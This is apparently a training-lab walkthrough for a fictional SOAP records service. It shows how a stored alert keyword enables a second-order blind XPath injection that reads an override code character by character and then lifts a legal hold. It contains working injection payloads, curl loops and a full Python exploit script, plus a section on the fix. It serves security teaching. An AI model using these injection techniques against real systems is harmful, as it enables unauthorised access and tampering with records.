# SOAP-INS-04 · Record alerts: a stored keyword to a lifted hold

**Goal:** lift the legal hold on the former supplier contract dispute and read the release reference it returns (new
after every reset).
**Engine:** PHP 8.4.27 DOMXPath on libxml2 2.9.14, XPath 1.0, no variable binding.
**Way in:** `/developers/soap` lists RecordsArchive but not its operations; the WSDL declares `GetMyAlerts`, which reads
back the record alert keyword employees save in the portal.
**Chain:** SOAP WSDL → the Record alerts page stores a keyword (second-order) → SOAP blind count (the override code)
→ SOAP `LiftHold` → the release reference.

## 1. Sign in to the API and to the portal

```http
POST /api/auth/token HTTP/1.1
Host: 127.0.0.1:8780
Content-Type: application/xml

<tokenRequest><username>jordan.reyes</username><password>LAB_ACCOUNT_PASSWORD</password></tokenRequest>
```

```bash
TOKEN=$(curl -s -H 'Content-Type: application/xml' --data "<tokenRequest><username>jordan.reyes</username><password>$LAB_ACCOUNT_PASSWORD</password></tokenRequest>" http://127.0.0.1:8780/api/auth/token | sed -nE 's/.*token="([^"]+)".*/\1/p')
```

The reply is `<tokenResponse token="nxc_…" expires="…"/>`; every SOAP call below sends `Authorization: Bearer $TOKEN`.

The page in step 2 needs a portal session (cookies and the form's CSRF token):

```bash
CSRF=$(curl -s -c jar -b jar http://127.0.0.1:8780/login | sed -nE 's/.*name="csrf_token" value="([^"]+)".*/\1/p')
curl -s -c jar -b jar -o /dev/null --data-urlencode "username=jordan.reyes" \
  --data-urlencode "password=$LAB_ACCOUNT_PASSWORD" --data-urlencode "csrf_token=$CSRF" http://127.0.0.1:8780/login
```

## 2. Step 1 (SOAP): what the WSDL declares

```bash
curl -s http://127.0.0.1:8780/soap/RecordsArchive?wsdl
```

- `GetMyAlerts` (no parts): "Your record alerts: your alert keyword and how many legal hold notices mention it. The
  keyword is set in the portal, under Record alerts.";
- `LiftHold(hold, overrideCode)`: "Lifts a legal hold whose lift has been approved, with the override code Legal and
  Compliance issued, and returns the release reference for the custodian's file. 10 attempts per 5 minutes."

## 3. Step 2 (page): the record alert keyword

**Documents → Record alerts** (`http://127.0.0.1:8780/settings/alerts`) stores one keyword per employee ("Up to 60 characters;
matching is case-sensitive"). Save one, then ask the service:

```bash
CSRF=$(curl -s -c jar -b jar http://127.0.0.1:8780/settings/alerts | sed -nE 's/.*name="csrf_token" value="([^"]+)".*/\1/p')
save() { curl -s -c jar -b jar -o /dev/null --data-urlencode "csrf_token=$CSRF" --data-urlencode "keyword=$1" http://127.0.0.1:8780/settings/alerts; }
save 'Preservation notice'
```

```http
POST /soap/RecordsArchive HTTP/1.1
Host: 127.0.0.1:8780
Content-Type: text/xml; charset=utf-8
SOAPAction: "urn:nexacorp:records-centre:2012#GetMyAlerts"
Authorization: Bearer <token>

<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:arc="urn:nexacorp:records-centre:2012" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">
  <soap:Body><arc:GetMyAlerts/></soap:Body>
</soap:Envelope>
```

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><arc:GetMyAlertsResponse xmlns:arc="urn:nexacorp:records-centre:2012"><arc:alerts><arc:alert><arc:keyword>Preservation notice</arc:keyword><arc:notices>3</arc:notices><arc:saved>2026-12-03T14:39:59Z</arc:saved></arc:alert></arc:alerts></arc:GetMyAlertsResponse></soap:Body></soap:Envelope>
```

Three notices mention it. The page accepts `Preservation notice'` as well (it checks only the length), and
GetMyAlerts then counts `0`, without a fault: the stored keyword is used later, inside a string literal.

## 4. Step 3 (SOAP, second-order blind): a count as an oracle

A model: `count(/registry/records-archive/notices/notice[contains(subject,'{keyword}')])`. Store a keyword that
closes the call and adds a condition; `~` matches no subject, and `('` gives the leftover `')` something to close:

```bash
count() {
  curl -s http://127.0.0.1:8780/soap/RecordsArchive -H 'Content-Type: text/xml; charset=utf-8' \
    -H 'SOAPAction: "urn:nexacorp:records-centre:2012#GetMyAlerts"' -H "Authorization: Bearer $TOKEN" \
    --data-binary '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:arc="urn:nexacorp:records-centre:2012"><soap:Body><arc:GetMyAlerts/></soap:Body></soap:Envelope>' \
    | sed -nE 's/.*<arc:notices>([0-9]+)<.*/\1/p'
}
save "~') or 1=1 or ('"; count     # 7: every notice
save "~') or 1=2 or ('"; count     # 0
```

One stored keyword per question, one count per answer. LiftHold needs an override code; look for it:

- `~') or count(//@override)=1 or ('` → 7: one `override` attribute (the approved lift);
- `~') or string-length(//@override)=8 or ('` → 7: eight characters.

Then one character per question (at most 60 characters per keyword; this one has 45):

```bash
CODE=""
for i in $(seq 1 8); do
  for c in A B C D E F G H J K L M N P Q R S T U V W X Y Z 2 3 4 5 6 7 8 9; do
    save "~') or substring(//@override,$i,1)=('$c') or ('"
    if [ "$(count)" != 0 ]; then CODE="$CODE$c"; break; fi
  done
done
save 'Preservation notice'; echo "$CODE"
```

At most 8 × 32 pairs of requests; the reference solution needs about 250 requests.

## 5. Step 4 (SOAP): lift the hold

The Legal archives page (`/documents/archives`) gives the former supplier contract dispute's hold: **LH-2025-02**.

```bash
curl -s http://127.0.0.1:8780/soap/RecordsArchive -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexacorp:records-centre:2012#LiftHold"' -H "Authorization: Bearer $TOKEN" --data-binary @- <<EOF
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:arc="urn:nexacorp:records-centre:2012" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema"><soap:Body><arc:LiftHold><hold xsi:type="xsd:string">LH-2025-02</hold><overrideCode xsi:type="xsd:string">$CODE</overrideCode></arc:LiftHold></soap:Body></soap:Envelope>
EOF
```

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><arc:LiftHoldResponse xmlns:arc="urn:nexacorp:records-centre:2012"><arc:hold ref="LH-2025-02" matter="Former supplier contract dispute"/><arc:status>lifted</arc:status><arc:approvedBy>E1005</arc:approvedBy><arc:releaseReference>RR-&lt;per-reset reference&gt;</arc:releaseReference></arc:LiftHoldResponse></soap:Body></soap:Envelope>
```

The release reference is issued by the lift itself: no query can read it (`count(//@reference)>0` counts 0), so
LiftHold is the only way to it. The lab is solved.

## 6. The fix

The patched build validates the keyword when it is saved (letters, digits, spaces and `. / _ -`; the page shows `Use
1 to 60 letters, digits, spaces, dots, slashes, dashes or underscores.`), and GetMyAlerts puts the stored keyword
into the expression only as a `DOMXPath::quote()` literal, so a keyword stored earlier is only text: the count never
flips, and the override code stays unknown.

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""SOAP-INS-04 reference solution: record alerts, from a stored keyword to a lifted legal hold.

1. SOAP: the RecordsArchive WSDL (/soap/RecordsArchive?wsdl) declares GetMyAlerts (your alert keyword and how many
   legal hold notices mention it) and LiftHold(hold, overrideCode); /developers/soap mentions neither.
2. Page: /settings/alerts stores the alert keyword. It only checks the length.
3. SOAP, second-order blind: GetMyAlerts pastes the stored keyword into contains(subject,'…') and returns only the
   count. A keyword ~') or <condition> or (' gives every notice when the condition holds and none when it does not:
   the lift's override code is read one character at a time, storing a new keyword for each question.
4. SOAP: LiftHold(LH-2025-02, code), the hold of the former supplier contract dispute (/documents/archives),
   returns the release reference.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "SOAP-INS-04"
USERNAME = "jordan.reyes"
SERVICE = "/soap/RecordsArchive"
NS = "urn:nexacorp:records-centre:2012"
MATTER = "Former supplier contract dispute"
MAX_KEYWORD = 60
# Override codes use upper-case letters and digits; the rest only in case they ever differ.
ALPHABET = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789IO01abcdefghijklmnopqrstuvwxyz-_"


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Client:
    """Bearer token for the SOAP service, a cookie session for the portal pages (redirects are not followed)."""

    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.actions = {}
        self.csrf = None
        self.pages = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()),
                                                 NoRedirect)
        self.api = urllib.request.build_opener()
        self.calls = 0

    def http(self, method, path, body=None, headers=None, page=False):
        req = urllib.request.Request(self.base + path, data=body.encode("utf-8") if body is not None else None,
                                     method=method, headers=headers or {})
        self.calls += 1
        try:
            with (self.pages if page else self.api).open(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")

    def soap(self, operation, parts=()):
        accessors = "".join(f'<{name} xsi:type="xsd:string">{html.escape(text, quote=False)}</{name}>'
                            for name, text in parts)
        envelope = ('<?xml version="1.0" encoding="utf-8"?>'
                    '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" '
                    f'xmlns:arc="{NS}" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" '
                    'xmlns:xsd="http://www.w3.org/2001/XMLSchema">'
                    f"<soap:Body><arc:{operation}>{accessors}</arc:{operation}></soap:Body></soap:Envelope>")
        return self.http("POST", SERVICE, envelope, {"Content-Type": "text/xml; charset=utf-8",
                                                     "SOAPAction": f'"{self.actions[operation]}"',
                                                     "Authorization": f"Bearer {self.token}"})

    def save_keyword(self, keyword):
        """POST /settings/alerts. A redirect means saved; the form again means refused (with its message)."""
        form = urllib.parse.urlencode({"csrf_token": self.csrf, "keyword": keyword})
        status, text = self.http("POST", "/settings/alerts", form,
                                 {"Content-Type": "application/x-www-form-urlencoded"}, page=True)
        if status in (302, 303):
            return None
        error = re.search(r'class="alert alert-error">([^<]*)<', text)
        return html.unescape(error.group(1)) if error else f"HTTP {status}"

    def notices(self):
        status, reply = self.soap("GetMyAlerts")
        count = re.search(r"<(?:\w+:)?notices>(\d+)<", reply)
        return int(count.group(1)) if status == 200 and count else None


def element(text, name):
    m = re.search(rf"<(?:\w+:)?{name}(?:\s[^>]*)?>([^<]*)</(?:\w+:)?{name}>", text)
    return html.unescape(m.group(1)) if m else None


def fault(text):
    m = re.search(r"<faultstring>([^<]*)</faultstring>", text)
    return html.unescape(m.group(1)) if m else None


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    c = Client(args.url)

    status, text = c.http("POST", "/api/auth/token",
                          f"<tokenRequest><username>{USERNAME}</username><password>{html.escape(args.password)}"
                          "</password></tokenRequest>", {"Content-Type": "application/xml"})
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"API sign-in failed (HTTP {status})")
    c.token = token.group(1)
    log(f"API token for {USERNAME}")

    # Step 1 (SOAP): the WSDL declares GetMyAlerts and LiftHold.
    status, wsdl = c.http("GET", SERVICE + "?wsdl")
    c.actions = dict((name, action) for action, name in re.findall(r'soapAction="([^"]*#(\w+))"', wsdl))
    if status != 200 or not {"GetMyAlerts", "LiftHold"} <= set(c.actions):
        finish(False, reason=f"the RecordsArchive WSDL does not declare GetMyAlerts (HTTP {status})")
    log(f"WSDL operations: {sorted(c.actions)}")

    # Step 2 (page): sign in to the portal; /settings/alerts stores the keyword GetMyAlerts reads back.
    status, text = c.http("GET", "/login", page=True)
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', text)
    if not csrf:
        finish(False, reason=f"no sign-in form (HTTP {status})")
    form = urllib.parse.urlencode({"username": USERNAME, "password": args.password, "csrf_token": csrf.group(1)})
    status, text = c.http("POST", "/login", form, {"Content-Type": "application/x-www-form-urlencoded"}, page=True)
    if status not in (200, 302, 303) or 'name="password"' in text:
        finish(False, reason=f"portal sign-in failed (HTTP {status})")
    status, text = c.http("GET", "/settings/alerts", page=True)
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', text)
    if status != 200 or not csrf:
        finish(False, reason=f"/settings/alerts is not available (HTTP {status})")
    c.csrf = csrf.group(1)
    problem = c.save_keyword("Preservation notice")
    log(f"keyword 'Preservation notice': {problem or 'saved'}; GetMyAlerts counts {c.notices()} notices")

    # Step 3 (SOAP, second-order blind): the stored keyword closes contains(subject,'…') and asks a question.
    def ask(condition):
        keyword = f"~') or {condition} or ('"
        if len(keyword) > MAX_KEYWORD:
            finish(False, reason=f"keyword over {MAX_KEYWORD} characters: {keyword}")
        problem = c.save_keyword(keyword)
        if problem:
            finish(False, reason=f"the page refuses the keyword: {problem}")
        count = c.notices()
        if count is None:
            finish(False, reason="GetMyAlerts gives no count")
        return count > 0

    if not (ask("1=1") and not ask("1=2")):
        finish(False, reason="the alert count does not change with the stored keyword")
    log("the stored keyword is evaluated: the count flips with the condition")
    name = next((n for n in ("overrideCode", "override-code", "override") if ask(f"count(//@{n})=1")), None)
    if name is None:
        finish(False, reason="no override code attribute in the archive")
    length = next((n for n in range(1, 33) if ask(f"string-length(//@{name})={n}")), None)
    if not length:
        finish(False, reason="could not read the override code's length")
    log(f"//@{name}: {length} characters")
    code = ""
    for i in range(1, length + 1):
        found = next((ch for ch in ALPHABET if ask(f"substring(//@{name},{i},1)=('{ch}')")), None)
        if found is None:
            finish(False, reason=f"character {i} is outside the alphabet")
        code += found
        log(f"override code so far: {code}")
    c.save_keyword("Preservation notice")
    log(f"{c.calls} requests")

    # Step 4 (page, then SOAP): the hold of the former supplier contract dispute, lifted with the code.
    status, page = c.http("GET", "/documents/archives", page=True)
    hold = None
    for row in re.findall(r"<tr>(.*?)</tr>", page, re.S):
        ref = re.search(r'href="/documents/archives/(LH-[\w-]+)"', row)
        if ref and MATTER.lower() in html.unescape(row).lower():
            hold = ref.group(1)
    if not hold:
        finish(False, reason=f"no legal hold for {MATTER} on /documents/archives (HTTP {status})")
    status, reply = c.soap("LiftHold", [("hold", hold), ("overrideCode", code)])
    reference = element(reply, "releaseReference")
    if status != 200 or not reference:
        finish(False, reason=f"LiftHold refused the code (HTTP {status}: {fault(reply)})")
    finish(True, hold=hold, override_code=code, release_reference=reference)


if __name__ == "__main__":
    main()
```
